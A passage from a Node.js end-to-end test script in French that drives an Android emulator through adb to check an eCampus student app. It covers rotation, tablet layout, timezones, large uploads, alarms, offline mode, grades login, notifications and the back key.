      const left = adb('shell', `run-as ${PKG} sh -c 'ls files/depots/${id} 2>/dev/null | wc -l'`).trim();
      check(`copie effacée après « Annuler la préparation » (${left})`, left === '0', left);
      p.close();
    } finally { adb('shell', 'rm -f /sdcard/Download/gros-120Mo.zip'); }
  },
  // Rotation de l'écran pendant la feuille de confirmation. Sur l'AVD ecampus-atd (image ATD d'Android 17), la rotation
  // fait tomber system_server (défaut de l'image, pas de l'appli) : cas lancé sur les autres versions.
  async rotation() {
    console.log('== Rotation');
    if (adb('shell', 'getprop', 'ro.boot.qemu.avd_name').trim() === 'ecampus-atd') {
      console.log('       non lancé sur l\'image ATD d\'Android 17 (la rotation y fait tomber system_server) : voir les autres versions');
      return;
    }
    const id = 1050;
    pushDownloads({ 'rotation.pdf': 'rot' });
    const p = await launch(); await settled(p);
    await p.js(`fetch("/api/assignments/${id}/deposit",{method:"DELETE"})`);
    await openAssignment(p, id);
    await p.tap(button('/^Ajouter des fichiers$/'));
    check('fichier choisi', !(await pickInDocumentsUI(['rotation.pdf'])) && await p.until(button('/^Envoyer$/'), 20000), 'échec');
    const r = await uiDeposit(p, [], { confirm: false });
    check('feuille de confirmation ouverte', /Confirmer le dépôt/.test(r.sheet ?? ''), JSON.stringify(r).slice(0, 200));
    const pid = adb('shell', 'pidof', PKG).trim();
    try {
      adb('shell', 'settings', 'put', 'system', 'accelerometer_rotation', '0');
      adb('shell', 'settings', 'put', 'system', 'user_rotation', '1');
      // Paysage large (861 px et plus) : la mise en page passe à deux volets et l'écran du devoir est remonté ; la feuille
      // de confirmation se ferme, le dépôt préparé doit rester affiché.
      await p.until('innerWidth > innerHeight', 20000); await sleep(1500);
      await p.until('document.querySelectorAll(".file.new").length === 1', 20000);
      const st = await p.js('({w: innerWidth, h: innerHeight, sheet: !!document.querySelector("dialog.sheet[open]"), files: document.querySelectorAll(".file.new").length})');
      check(`paysage : dépôt préparé toujours affiché, appli non relancée (${JSON.stringify(st)})`, st.w > st.h && st.files === 1 && adb('shell', 'pidof', PKG).trim() === pid, JSON.stringify(st));
      if (st.sheet) await p.tap(button('/^Annuler$/'));
    } finally {
      adb('shell', 'settings', 'put', 'system', 'user_rotation', '0');
      await sleep(2000);
    }
    await p.js(`fetch("/api/assignments/${id}/deposit",{method:"DELETE"})`);
    p.close();
  },
  // Mode tablette (grand écran) : liste et détail côte à côte.
  async tablette() {
    console.log('== Tablette');
    // Tablette de 10 pouces en paysage (2560 x 1600 à 320 dpi : 1280 px CSS de large), réglée avant l'ouverture de l'appli
    // comme sur un vrai appareil ; en portrait (800 px), un seul volet est voulu (seuil : 861 px).
    adb('shell', 'wm', 'size', '2560x1600'); adb('shell', 'wm', 'density', '320');
    await sleep(3000);
    let p;
    try {
      p = await launch(); await settled(p);
      await p.js('location.hash="#/courses"'); await sleep(1500);
      await p.tap(sel('.pane-list button.item')); await sleep(1500);
      const two = await p.js('(()=>{const v=(c)=>{const e=document.querySelector(c); if(!e) return false; const r=e.getBoundingClientRect(); return r.width>0 && r.left>=0 && r.right<=innerWidth+1};return {liste:v(".pane-list"), detail:v(".pane-detail"), w: innerWidth}})()');
      check(`tablette : liste et détail côte à côte (${JSON.stringify(two)})`, two.liste && two.detail, JSON.stringify(two));
    } finally { p?.close(); adb('shell', 'wm', 'size', 'reset'); adb('shell', 'wm', 'density', 'reset'); await sleep(2000); }
  },
  // Fuseau du téléphone changé (étudiant en voyage) : heures affichées en heure de Paris, alarmes aux mêmes instants.
  async fuseau() {
    console.log('== Changement de fuseau horaire');
    const tz0 = adb('shell', 'getprop', 'persist.sys.timezone').trim() || 'Etc/UTC';
    const whens = () => adb('shell', 'dumpsys', 'alarm').split('\n').filter((l) => /Alarm\{/.test(l) && l.includes(PKG) && /RTC/.test(l)).map((l) => l.match(/origWhen (\d+)/)?.[1]).sort().join();
    const seen = async (p) => p.js('({items: [...document.querySelectorAll(".item")].slice(0, 5).map(e=>e.innerText.replace(/\\s+/g," ")).join(" | "), plan: 0})');
    try {
      setTimezone('Europe/Paris');
      // Synchro complète (emploi du temps compris) avant chaque relevé : mêmes données des deux côtés.
      let p = await launch(); await settled(p); await syncNow(p); await settled(p); await sleep(3000);
      for (let i = 0; i < 20 && !whens(); i++) await sleep(1000);
      const a = await seen(p), al = whens(), plan = await p.js('fetch("/api/reminders").then(r=>r.json()).then(l=>l.map(x=>x.at).join())');
      p.close();
      setTimezone('America/New_York');
      await sleep(2000);
      p = await launch(); await settled(p); await syncNow(p); await settled(p); await sleep(3000);
      const b = await seen(p), bl = whens(), plan2 = await p.js('fetch("/api/reminders").then(r=>r.json()).then(l=>l.map(x=>x.at).join())');
      check(`heures affichées identiques (Paris / New York) : ${a.items.slice(0, 90)}…`, a.items === b.items && a.items.length > 0, `${a.items}\n≠ ${b.items}`);
      check('rappels prévus aux mêmes instants', plan === plan2 && plan.length > 0, `${plan.slice(0, 80)} ≠ ${plan2.slice(0, 80)}`);
      // Avant Android 9, dumpsys alarm ne donne que des délais relatifs (pas d'instant d'origine) : comparaison impossible.
      if (SDK >= 28) check(`alarmes Android aux mêmes instants (${al.split(',').length})`, al === bl && al.length > 0, 'différentes');
      else console.log('       instants des alarmes non comparés (dumpsys alarm sans origWhen avant Android 9)');
      p.close();
    } finally { setTimezone(tz0); }
  },
  // Moodle de test : fichier de 120 Mo envoyé pour de vrai (envoi en flux par morceaux, limites de PHP), puis vérifié.
  async moodlegros() {
    console.log('== Moodle de test : fichier de 120 Mo');
    const dir = `${process.env.TMPDIR || '/tmp'}/e2e-gros-${process.pid}`;
    mkdirSync(dir, { recursive: true });
    execFileSync('dd', ['if=/dev/urandom', `of=${dir}/video-120Mo.mp4`, 'bs=1048576', 'count=120'], { stdio: 'ignore' });
    execFileSync('adb', ['-s', S, 'push', `${dir}/video-120Mo.mp4`, '/sdcard/Download/'], { stdio: 'ignore' });
    rmSync(dir, { recursive: true, force: true });
    scanDownloads(['video-120Mo.mp4']);
    try {
      const p = await launch(); await settled(p);
      const ids = await p.js('fetch("/api/overview").then(r=>r.json()).then(o=>Object.fromEntries(o.assignments.map(a=>[a.name,a.id])))');
      await openAssignment(p, ids['Devoir simple']);
      const t0 = Date.now();
      const r = await uiDeposit(p, ['video-120Mo.mp4']);
      check(`120 Mo reçus et vérifiés par Moodle en ${Math.round((Date.now() - t0) / 1000)} s (« ${(r.result ?? r.error ?? '').replace(/\s+/g, ' ').slice(0, 100)} »)`, /bien reçu/.test(r.result ?? '') && /120 Mo/.test(r.result), JSON.stringify(r).slice(0, 300));
      check('appli toujours en marche', !!adb('shell', 'pidof', PKG).trim(), 'arrêtée');
      p.close();
    } finally { adb('shell', 'rm -f /sdcard/Download/video-120Mo.mp4'); }
  },
  async rappels() {
    console.log('== Étape 4 : rappels locaux');
    tryAdb('shell', 'pm', 'grant', PKG, 'android.permission.POST_NOTIFICATIONS');
    let p = await launch(); await settled(p);
    const plan = await p.js('fetch("/api/reminders").then(r=>r.json())');
    // Programmées par le natif quelques secondes après l'ouverture (fin de la synchro) : attendues 20 s au plus.
    let n = alarms();
    for (let i = 0; i < 20 && n < plan.length; i++) { await sleep(1000); n = alarms(); }
    check(`rappels programmés en alarmes Android (${n} alarmes, ${plan.length} prévus)`, n > 0 && n >= plan.length, `${n} / ${plan.length}`);
    await fetch(`${MOCK}/__newassign`);
    const count = () => adb('shell', 'dumpsys', 'notification', '--noredact').split('android.title=String (Nouveau devoir)').length - 1;
    const c0 = count();
    await syncNow(p); await settled(p);
    // L'alerte passe par une alarme (une seconde plus tard) : on la guette jusqu'à 20 s.
    let c1 = c0;
    for (let i = 0; i < 20 && c1 === c0; i++) { await sleep(1000); c1 = count(); }
    check(`alerte « Nouveau devoir » affichée (${c0} avant, ${c1} après)`, c1 > c0, `${c0} / ${c1}`);
    p.close();
  },
  // Long (redémarrage complet de l'émulateur) : à lancer seul, « node tools/e2e-emulator.mjs redemarrage ».
  async redemarrage() {
    console.log('== Étape 4 : rappels après redémarrage du téléphone (appli non rouverte)');
    const before = alarms();
    adb('reboot'); await sleep(90000);
    for (let i = 0; i < 40; i++) { try { if (adb('shell', 'getprop', 'sys.boot_completed').trim() === '1') break; } catch { /* pas encore là */ } await sleep(5000); }
    await sleep(20000);
    const after = alarms();
    check(`alarmes restaurées (${before} avant, ${after} après)`, before > 0 && after === before, `${before} / ${after}`);
  },
  async fichiers() {
    console.log('== Étape 3 : fichiers hors ligne (téléchargement natif)');
    let p = await launch(); await settled(p);
    const firstFile = 'fetch("/api/courses").then(r=>r.json()).then(l=>fetch("/api/courses/"+l[0].id)).then(r=>r.json()).then(c=>{const f=c.sections.flatMap(s=>s.modules).flatMap(m=>m.files)[0];return {course:c.id,u:new URL(f.url,location.origin).searchParams.get("u"),offline:f.offline}})';
    await p.js('fetch("/api/files",{method:"DELETE"})');
    const f = await p.js(firstFile);
    const dl = await p.js(`fetch("/api/files/fetch",{method:"POST",body:JSON.stringify({u:${JSON.stringify(f.u)}})}).then(r=>r.json())`);
    check(`fichier téléchargé (${JSON.stringify(dl)})`, dl.ok && dl.cached === false, JSON.stringify(dl));
    const ls = adb('shell', 'run-as', PKG, 'ls', '-l', `files/${dl.path}`).trim();
    check('fichier présent dans le dossier privé, sans .part', /contenu|\d/.test(ls) && !ls.includes('.part'), ls);
    const st = await p.js(firstFile);
    check('marqué « hors ligne »', st.offline === 'ok', JSON.stringify(st)); p.close();
    airplane(true); await sleep(3000);
    try {
      p = await launch(4000);
      const off = await p.js(`fetch("/api/files/fetch",{method:"POST",body:JSON.stringify({u:${JSON.stringify(f.u)}})}).then(r=>r.json())`);
      check('ouvrable en mode avion', off.ok && off.cached, JSON.stringify(off));
      const u = await p.js('fetch("/api/files/usage").then(r=>r.json())');
      check(`espace utilisé affiché (${JSON.stringify(u)})`, u.count >= 1 && u.bytes > 0, JSON.stringify(u));
      p.close();
    } finally { airplane(false); await sleep(5000); }
    await fetch(`${MOCK}/__touch`);
    p = await launch(4000); await settled(p);
    const mod = await p.js(firstFile);
    check('nouvelle version sur eCampus signalée', mod.offline === 'modified', JSON.stringify(mod));
    p.close();
  },
  // Accueil : ordre des deux cartes, repli sans emploi du temps.
  async accueil() {
    console.log("== Accueil : le prochain cours au-dessus du prochain devoir");
    const p = await launch(); await settled(p);
    const cards = '[...document.querySelectorAll(".pg[data-on=true] .now .card, .screen.list .now .card")].filter(e=>e.offsetWidth).map(e=>({k:e.querySelector(".kind").textContent,n:e.querySelector(".nmain b").textContent,y:Math.round(e.getBoundingClientRect().top)}))';
    const ical = (url) => p.js(`fetch("/api/settings/ical",{method:"PUT",body:${JSON.stringify(JSON.stringify({ url }))}}).then(async r=>r.status+" "+await r.text())`);
    // Un cours a déjà commencé : c'est le suivant qui s'affiche.
    const set = await ical(`${SITE}/cal/ical/G1-FICTIF/schedule.ics?encours=1`);
    try {
      await syncNow(p);
      await p.until(`${cards}.length === 2`, 15000);
      const two = await p.js(cards);
      check(`cours puis devoir (${JSON.stringify(two)})`, two.length === 2 && /cours/i.test(two[0].k) && !/cours/i.test(two[1].k) && two[0].y < two[1].y, set);
      const started = await p.js('fetch("/api/calendar").then(r=>r.json()).then(k=>k.filter(e=>e.kind==="edt"&&e.start<Date.now()/1000&&e.end>Date.now()/1000).map(e=>e.name))');
      check(`cours commencé (${started}) : la carte montre le suivant`, started.length === 1 && two[0]?.k === 'Prochain cours' && /Fondamentaux/.test(two[0].n), JSON.stringify(two));
      const names = await p.js('[document.querySelector(".screen.list h1").firstChild.textContent, document.querySelector(".tabbar .tab").textContent.trim().replace(/\\d+$/, "").trim()]');
      check(`titre et onglet : Accueil (${names})`, names.every((n) => n === 'Accueil'), names);
      shot('accueil');
      await p.tap('document.querySelector(".pg[data-on=true] .now button.card, .screen.list .now button.card")'); await sleep(1500);
      check('carte du cours touchée : agenda ouvert', await p.js('location.hash') === '#/calendar', await p.js('location.hash'));
      await p.js('location.hash="#/"'); await sleep(1000);
    } finally { await ical(''); }
    await syncNow(p);
    check('sans emploi du temps : la carte du devoir seule', await p.until(`${cards}.length === 1`, 15000), JSON.stringify(await p.js(cards)));
    p.close();
  },
  async ecrans() {
    console.log('== Étape 2 : tous les écrans lisibles hors ligne');
    let p = await launch(); await settled(p);
    const counts = 'Promise.all(["/api/courses","/api/calendar","/api/news"].map(u=>fetch(u).then(r=>r.json()))).then(([c,k,n])=>({cours:c.length,agenda:k.length,annonces:n.announcements.length}))';
    const before = await p.js(counts); p.close();
    check(`données synchronisées (${JSON.stringify(before)})`, before.cours > 0 && before.agenda > 0 && before.annonces > 0, JSON.stringify(before));
    airplane(true); await sleep(3000);
    try {
      p = await launch(5000); await settled(p);
      const after = await p.js(counts);
      check(`mêmes données en mode avion (${JSON.stringify(after)})`, JSON.stringify(after) === JSON.stringify(before), JSON.stringify(after));
      p.close();
    } finally { airplane(false); await sleep(5000); }
  },
  async avion() {
    console.log('== Mode avion');
    // Référence prise après une synchro complète et terminée (aucune reprise d'un cas précédent en cours).
    let p = await launch(); await settled(p); await syncNow(p); const before = await settled(p); p.close();
    airplane(true); await sleep(3000);
    try {
      p = await launch(5000);
      const [o, ms] = await timed(p, overview);
      check(`devoirs lisibles (${o?.n} avant ${before?.n}, lecture ${ms} ms)`, o?.n === before?.n && o.n > 0, JSON.stringify(o));
      const rows = await p.js('document.querySelectorAll(".item").length');
      check(`liste affichée (${rows} lignes)`, rows > 0, rows);
      console.log(`       ${await p.js('document.querySelector(".syncinfo")?.textContent')}`);
      await settled(p); await syncNow(p);
      const after = await settled(p);
      check('synchro en échec signalée, données gardées', !!after.error && after.n === before.n && after.finished === before.finished, JSON.stringify(after));
      console.log(`       bannière : ${await p.js('document.querySelector(".banner")?.textContent ?? "aucune"')}`);
      p.close();
    } finally { airplane(false); await sleep(5000); }
  },
  // Notes ScoDoc par l'interface : connexion avec « Garder mes identifiants », bulletin à l'écran, reconnexion automatique
  // après expiration du token, alerte « Nouvelle note » du Worker appli fermée, puis « Oublier » dans les Réglages.
  async notes() {
    console.log('== Notes : identifiants gardés à la connexion, bulletin, reconnexion automatique, nouvelle note, oubli');
    await fetch(`${MOCK}/__grade?on=0`);
    tryAdb('shell', 'pm', 'grant', PKG, 'android.permission.POST_NOTIFICATIONS');
    let p = await launch(); await settled(p);
    await p.js('fetch("/api/auth/logout",{method:"POST"})');
    p.close(); p = await launch(); await sleep(1500);
    const dialog = 'document.querySelector("dialog[aria-label=\\"Connexion à eCampus\\"][open]")';
    if (!(await p.until(dialog, 6000))) {
      await openSettings(p); await sleep(800);
      await p.tap('[...document.querySelectorAll("dialog[open] button")].find(b=>/^Se connecter$/.test(b.textContent.trim()))');
    }
    check('feuille de connexion ouverte', await p.until(dialog, 8000), await p.js('JSON.stringify([...document.querySelectorAll("dialog")].map(d=>[d.getAttribute("aria-label"),d.open]))'));
    await sleep(1500);
    check('case « Garder mes identifiants » touchée', await p.tap(`${dialog}?.querySelector("button[aria-label=\\"Garder mes identifiants\\"]")`), 'absente');
    check('case cochée', await p.until(`${dialog}?.querySelector("button[aria-label=\\"Garder mes identifiants\\"]")?.getAttribute("aria-checked")==="true"`, 3000), 'décochée');
    const top = topActivity;
    let opened = false;
    for (let i = 0; i < 3 && !opened; i++) {
      await p.tap(button('/^Ouvrir la page de connexion$/'));
      for (let k = 0; k < 10 && !opened; k++) { await sleep(500); opened = /LoginActivity/.test(top()); }
    }
    check('page de connexion ouverte', opened, top().trim());
    let l = await loginPage(SITE);
    await l.until('document.readyState==="complete" && document.querySelector(".login-identityprovider-btn")');
    await l.tap('[...document.links].find(a=>/Versailles/.test(a.textContent))');
    await l.until('location.pathname.startsWith("/cas/") && document.readyState==="complete"');
    l.close(); l = await loginPage(SITE);
    await l.until('document.querySelector("input[name=username]")');
    // Saisie au clavier et envoi par le bouton, comme un humain : c'est l'envoi du formulaire que l'appli écoute.
    await l.type('document.querySelector("input[name=username]")', 'etudiant');
    await l.type('document.querySelector("input[name=password]")', 'mot-de-passe-fictif');
    await l.tap('document.querySelector("form button")');
    l.close();
    let o = null;
    for (let i = 0; i < 40; i++) { await sleep(1000); o = await p.js('fetch("/api/overview").then(r=>r.json()).then(o=>({tok:o.setup.tokenSet,creds:o.setup.creds,run:o.sync.running,err:o.sync.error}))').catch(() => null); if (o?.tok && !o.run) break; }
    check(`connecté, identifiants gardés (${JSON.stringify(o?.creds)})`, o?.tok === true && o.creds?.stored === true && o.creds.user === 'etudiant', JSON.stringify(o));
    check('onglet « Notes » affiché', await p.until('[...document.querySelectorAll(".tabbar .tab")].some(b=>/Notes/.test(b.textContent))', 5000), 'absent');
    await p.tap('[...document.querySelectorAll(".tabbar .tab")].find(b=>/Notes/.test(b.textContent))');
    const avg = sel('.gsum .count');
    check('moyenne générale 13,50 à l\'écran', await p.until(`(${avg})?.textContent.startsWith("13,50")`, 15000), await p.js(`(${avg})?.textContent ?? "absente"`));
    check('crédit Scodoc_Notes : pastille GitHub touchée', await p.tap(sel('.gcredit .ghpill')), 'absente');
    let away = '';
    for (let i = 0; i < 15 && (!away || away.includes(PKG)); i++) { await sleep(700); away = topActivity(); }
    check(`page GitHub ouverte hors de l'appli (${away.trim().split(' ').slice(-2).join(' ')})`, !!away && !away.includes(PKG), away.trim());
    adb('shell', 'input', 'keyevent', 'KEYCODE_BACK'); await sleep(1500);
    shot('credit');
    await p.tap(sel('details.gmod summary'));
    await sleep(800);
    const ev = await p.js(`(${sel('details.gmod[open]')})?.innerText ?? ""`);
    check('ressource dépliée : « Contrôle » noté 14,00', /Contrôle/.test(ev) && /14,00/.test(ev), ev.replace(/\s+/g, ' '));

    console.log('-- détail d\'une évaluation et répartition de la promo (lue par le natif)');
    const text = (css) => p.js(`((${sel(css)})?.innerText ?? "").replace(/\\s+/g, " ")`);
    await p.tap(sel('.gev summary')); await sleep(500);
    const stat = await text('.gev .gstat'), poids = await text('.gpoids');
    check(`plus basse, moyenne, plus haute (${stat})`, /4,50.*12,10.*18,00/.test(stat), stat || 'absentes');
    check(`poids par compétence (${poids})`, /Administrer les réseaux \(fictif\) 1 Connecter les entreprises \(fictif\) 0,5/.test(poids), poids || 'absents');
    await p.tap(button('/^Voir la répartition$/'));
    check('histogramme affiché', await p.until(sel('.gplot[role=slider]'), 20000), await text('.gspread'));
    check('sa propre tranche annoncée', (await text('.gread')) === '3 notes entre 14 et 15, dont la tienne', await text('.gread'));
    await sleep(600);
    shot('repartition');
    await p.tap(sel('.gcol:nth-child(11)'));
    check('barre touchée : son nombre de notes', await p.until(`(${sel('.gread')})?.textContent === "3 notes entre 10 et 11"`, 3000), await text('.gread'));
    await p.tap(button('/^Masquer$/'));
    check('« Masquer » referme l\'histogramme', await p.until(`!(${sel('.gplot')})`, 3000), 'encore là');
    // Sans réseau : message lisible, puis « Réessayer » une fois le réseau revenu.
    const tp = '[...document.querySelectorAll(".gev")].find(e=>/TP noté/.test(e.textContent))';
    airplane(true); await sleep(3000);
    try {
      await p.tap(sel('details.gmod:not([open]) summary')); await sleep(500);
      check('« TP noté » déplié', await p.tap(`${tp}?.querySelector("summary")`), 'absent'); await sleep(500);
      check('« Voir la répartition » touché', await p.tap(`${tp}?.querySelector(".btn.gsee")`), 'absent');
      const failed = '[...document.querySelectorAll(".gspread [role=status]")].map(e=>e.textContent).join()';
      check('sans réseau : panne expliquée', await p.until(`/bulletins|connexion/.test(${failed})`, 30000), await p.js(failed));
      console.log(`       message : ${await p.js(failed)}`);
    } finally { airplane(false); await sleep(5000); }
    await p.tap(button('/^Réessayer$/'));
    check('« Réessayer » : trop peu de notes, rien de dévoilé', await p.until('[...document.querySelectorAll(".gspread")].some(e=>/Trop peu de notes/.test(e.textContent))', 25000), await text('.gspread'));

    console.log('-- token expiré : reconnexion automatique sans geste');
    await fetch(`${MOCK}/__rotate`);
    o = await syncNow(p);
    check(`synchro menée à bout après reconnexion automatique (${JSON.stringify(o)})`, !o.error && o.n > 0, JSON.stringify(o));
    const banner = await p.js('[...document.querySelectorAll(".banner.err")].map(b=>b.textContent).join(" | ")');
    check('aucune bannière « session expirée »', !/expiré/.test(banner), banner);
    await fetch(`${MOCK}/__rotate?to=0123456789abcdef0123456789abcdef`);
    o = await syncNow(p);
    check('jeton d\'origine retrouvé par une seconde reconnexion', !o.error, JSON.stringify(o));

    console.log('-- appli fermée : nouvelle note signalée par le Worker');
    await fetch(`${MOCK}/__grade?on=1`);
    await p.js('Capacitor.Plugins.Ecampus.runBackgroundNow()');
    p.close();
    adb('shell', 'input', 'keyevent', 'KEYCODE_HOME');
    let notes = '';
    for (let i = 0; i < 45 && !notes.includes('Partiel fictif'); i++) { await sleep(2000); notes = adb('shell', 'dumpsys', 'notification', '--noredact'); }
    check('alerte « Nouvelle note » : Partiel fictif', /Nouvelle note/.test(notes) && /Partiel fictif/.test(notes), 'absente');
    check('note absente de l\'alerte (écran verrouillé)', !/Partiel fictif[^\n]*9,00/.test(notes), 'affichée');
    check('ancienne note non signalée à nouveau', !/· Contrôle/.test(notes), 'signalée');

    p = await launch(5000);
    check('Réglages ouverts', await openSettings(p), 'feuille fermée');
    await p.until(button('/^Oublier$/')); // identifiants connus quelques secondes après un démarrage à froid
    check('« Oublier » touché', await p.tap(button('/^Oublier$/')), 'absent');
    await sleep(600);
    check('« Oublier » confirmé', await p.tap('document.querySelector(".setgroup.confirm .btn.danger")'), 'confirmation absente');
    o = null;
    for (let i = 0; i < 10; i++) { await sleep(500); o = await p.js('fetch("/api/grades").then(r=>r.json()).then(g=>({on:g.status.configured,b:!!g.bulletin}))'); if (!o.on) break; }
    check(`identifiants et bulletin effacés (${JSON.stringify(o)})`, o.on === false && o.b === false, JSON.stringify(o));
    // L'onglet reste, sur l'écran « Notes non activées » qui propose de les réactiver.
    p.js('document.querySelector("dialog[open]")?.close()');
    await p.tap('[...document.querySelectorAll(".tabbar .tab")].find(b=>/Notes/.test(b.textContent))');
    check('onglet « Notes » : écran d\'activation', await p.until('[...document.querySelectorAll(".empty b")].some(b=>/Notes non activées/.test(b.textContent))', 5000), 'absent');
    p.close();
    await fetch(`${MOCK}/__grade?on=0`);
  },
  async avertissement() {
    console.log('== Avertissement du premier lancement : montré une fois, avant la connexion');
    let p = await launch(5000);
    await p.js('fetch("/api/auth/logout",{method:"POST"}).then(()=>localStorage.removeItem("avertissement-lu"))'); await sleep(1500); p.close();
    p = await launch(6000, { keepNotice: true });
    const login = '!!document.querySelector("dialog[aria-label=\\"Connexion à eCampus\\"][open]")';
    check('avertissement affiché, seul', await p.js(noticeOpen) && !(await p.js(login)), 'absent ou connexion déjà ouverte');
    check('« J\'ai compris » touché', await p.tap(button('/^J.ai compris$/')), 'absent');
    check('connexion proposée ensuite', await p.until(login, 5000), 'fermée');
    check('avertissement fermé avant que la connexion s\'ouvre', !(await p.js(noticeOpen)), 'encore ouvert');
    await sleep(1500); p.close();
    p = await launch(6000, { keepNotice: true });
    check('pas remontré à la réouverture', !(await p.js(noticeOpen)), 'revenu');
    p.close();
    await CASES.connexion(); // les cas suivants supposent une session ouverte
  },
  // Message de l'auteur : notification appli fermée (une seule), bandeau à l'accueil, masqué pour de bon ; puis nouveautés.
  async messages() {
    console.log('== Messages de l\'auteur et nouveautés après une mise à jour');
    tryAdb('shell', 'pm', 'grant', PKG, 'android.permission.POST_NOTIFICATIONS');
    await fetch(`${MOCK}/__annoncer`);
    let p = await launch(); await settled(p);
    const id = `essai-${Date.now()}`, title = `Message ${id}`;
    await fetch(`${MOCK}/__annoncer?id=${id}&title=${encodeURIComponent(title)}&body=Texte`);
    // Deux passages programmés d'avance : une fois l'appli en arrière-plan, son JS est en pause.
    await p.js('Capacitor.Plugins.Ecampus.runBackgroundNow()'); await p.js('Capacitor.Plugins.Ecampus.runBackgroundNow({delay:75})'); p.close();
    adb('shell', 'input', 'keyevent', 'KEYCODE_HOME');
    const count = () => tryAdb('shell', 'dumpsys', 'notification', '--noredact').split('\n').filter((l) => l.includes(title)).length;
    let n = 0;
    for (let i = 0; i < 40 && !n; i++) { await sleep(2000); n = count(); }
    check('notification reçue appli fermée', n > 0, 'absente');
    // Second passage du Worker sans rouvrir l'appli, texte corrigé entre-temps : s'il apparaissait, elle aurait été renvoyée.
    await fetch(`${MOCK}/__annoncer?id=${id}&title=${encodeURIComponent(title)}&body=TexteCorrige`);
    const lus = async () => (await (await fetch(`${MOCK}/__stats`)).json()).annoncesLues;
    const avant = await lus();
    for (let i = 0; i < 80 && (await lus()) <= avant; i++) await sleep(2000);
    await sleep(3000);
    check(`second passage fait (${avant} puis ${await lus()} lectures)`, (await lus()) > avant, 'le Worker n\'a pas relu');
    check('même message : une seule notification', !tryAdb('shell', 'dumpsys', 'notification', '--noredact').includes('TexteCorrige'), 'renvoyée');
    p = await launch(5000);
    const seen = `[...document.querySelectorAll(".banner.message")].some(b=>b.textContent.includes(${JSON.stringify(title)}))`;
    check('bandeau à l\'accueil', await p.until(seen, 10000), 'absent');
    check('« Masquer » touché', await p.tap(sel('button[aria-label="Masquer ce message"]')), 'absent');
    await sleep(800);
    await p.js('localStorage.setItem("version-vue","0.8.1")'); await sleep(7000); p.close(); // le temps que la WebView l'écrive sur disque
    p = await launch(6000, { keepNotice: true });
    check('message masqué ne revient pas', !(await p.js(seen)), 'revenu');
    const news = 'document.querySelector("dialog[aria-label=\\"Nouveautés\\"][open]")';
    check('nouveautés affichées après une mise à jour', await p.until(`${news}?.querySelector("li")`, 8000), 'absentes');
    await sleep(800); await p.tap(button('/^Continuer$/')); await sleep(1000); p.close();
    p = await launch(6000, { keepNotice: true });
    check('nouveautés montrées une seule fois', !(await p.js(`!!${news}`)), 'revenues');
    p.close();
    await fetch(`${MOCK}/__annoncer`);
  },
  // Touche Retour d'Android, un niveau à la fois : cours ouvert, onglet, recherche, feuille, fiche ; quitter seulement depuis
  // « À rendre » sans rien d'ouvert.
  async retour() {
    console.log('== Touche Retour : un niveau à la fois');
    const p = await launch(); await settled(p);
    const backKey = async () => { adb('shell', 'input', 'keyevent', 'KEYCODE_BACK'); await sleep(1200); };
    const hash = () => p.js('location.hash || "#/"');
    await p.tap('[...document.querySelectorAll(".tabbar .tab")].find(b=>/Cours/.test(b.textContent))'); await sleep(1200);
    await p.tap(sel('.pane-list button.item')); await sleep(1500);
    const inCourse = await hash();
    check(`cours ouvert (${inCourse})`, /^#\/courses\/\d+/.test(inCourse), inCourse);
    await backKey();
    check('Retour : liste des cours', (await hash()) === '#/courses', await hash());
    await backKey();
    check('Retour : onglet « À rendre »', (await hash()) === '#/', await hash());
    await p.tap(sel('button[aria-label="Rechercher"]')); await sleep(800);
    check('recherche ouverte', await p.until('!!document.querySelector(".searchbar")', 3000), 'fermée');
    // Clavier ouvert dans le champ : le premier Retour le ferme (comportement d'Android), le suivant ferme la recherche.
    await backKey();
    if (await p.js('!!document.querySelector(".searchbar")')) await backKey();
    check('Retour : recherche fermée, on reste sur « À rendre »', !(await p.js('!!document.querySelector(".searchbar")')) && (await hash()) === '#/', await hash());
    check('Réglages ouverts', await openSettings(p), 'feuille fermée');
    await backKey();
    check('Retour : feuille fermée', !(await p.js('!!document.querySelector("dialog[open]")')) && (await hash()) === '#/', await hash());
    await p.tap(sel('.pg[data-on=true] button.item')); await sleep(1500);
    check(`fiche ouverte (${await hash()})`, /^#\/a\/\d+/.test(await hash()), await hash());
    await backKey();
    check('Retour : liste « À rendre »', (await hash()) === '#/', await hash());
    check('appli toujours au premier plan', /MainActivity/.test(topActivity()), topActivity().trim());
    p.close();
    await backKey();
    check('Retour depuis « À rendre » : l\'appli se ferme', !/ecampus.*MainActivity/.test(topActivity()), topActivity().trim());
  },
  // Vrai eCampus et vrai ScoDoc (APK « reeltest », E2E_PKG=io.github.sphyserx.ecampus.reel) : connexion UVSQ avec
  // « Garder mes identifiants », puis synchro. E2E_CREDS : fichier hors dépôt, identifiant, mot de passe et (facultatif) lien
  // d'emploi du temps, un par ligne.
  // Les valeurs ne sont jamais affichées : seuls des états, des hôtes et des nombres sortent.
  async reel() {
    console.log('== Vrai eCampus : connexion UVSQ, emploi du temps et bulletin');
    const [user, pass, ical] = readFileSync(process.env.E2E_CREDS, 'utf8').split('\n').map((x) => x.replace(/\r$/, ''));
    let p = await launch(6000);
    const dialog = 'document.querySelector("dialog[aria-label=\\"Connexion à eCampus\\"][open]")';
    if (!(await p.until(dialog, 8000))) { await openSettings(p); await sleep(800); await p.tap('[...document.querySelectorAll("dialog[open] button")].find(b=>/^Se connecter$/.test(b.textContent.trim()))'); }
    check('feuille de connexion ouverte', await p.until(dialog, 8000), 'fermée');
    await sleep(1500);
    await p.tap(`${dialog}?.querySelector("button[aria-label=\\"Garder mes identifiants\\"]")`);
    const top = topActivity;
    let opened = false;
    for (let i = 0; i < 3 && !opened; i++) { await p.tap(button('/^Ouvrir la page de connexion$/')); for (let k = 0; k < 10 && !opened; k++) { await sleep(500); opened = /LoginActivity/.test(top()); } }
    check('page de connexion ouverte', opened, 'non');
    const where = (l) => l.js('location.host + location.pathname');
    let l = await devtools((u) => !u.startsWith('https://localhost'), 20);
    await l.until('document.readyState==="complete" && [...document.links].some(a=>/Versailles/.test(a.textContent))', 20000);
    check('choix de l\'établissement : UVSQ touché', await l.tap('[...document.links].find(a=>/Versailles/.test(a.textContent))'), await where(l));
    l.close(); await sleep(4000);
    l = await devtools((u) => !u.startsWith('https://localhost') && !u.startsWith('https://ecampus.paris-saclay.fr'), 20);
    const form = await l.until('document.readyState==="complete" && document.querySelector("input[type=password]")', 20000);
    console.log(`       page de connexion : ${await where(l)}`);
    check('formulaire de connexion UVSQ affiché', form, 'absent');
    const typed = [await l.type('document.querySelector("input[name=username], input#username, input[type=text]")', user),
      await l.type('document.querySelector("input[type=password]")', pass)];
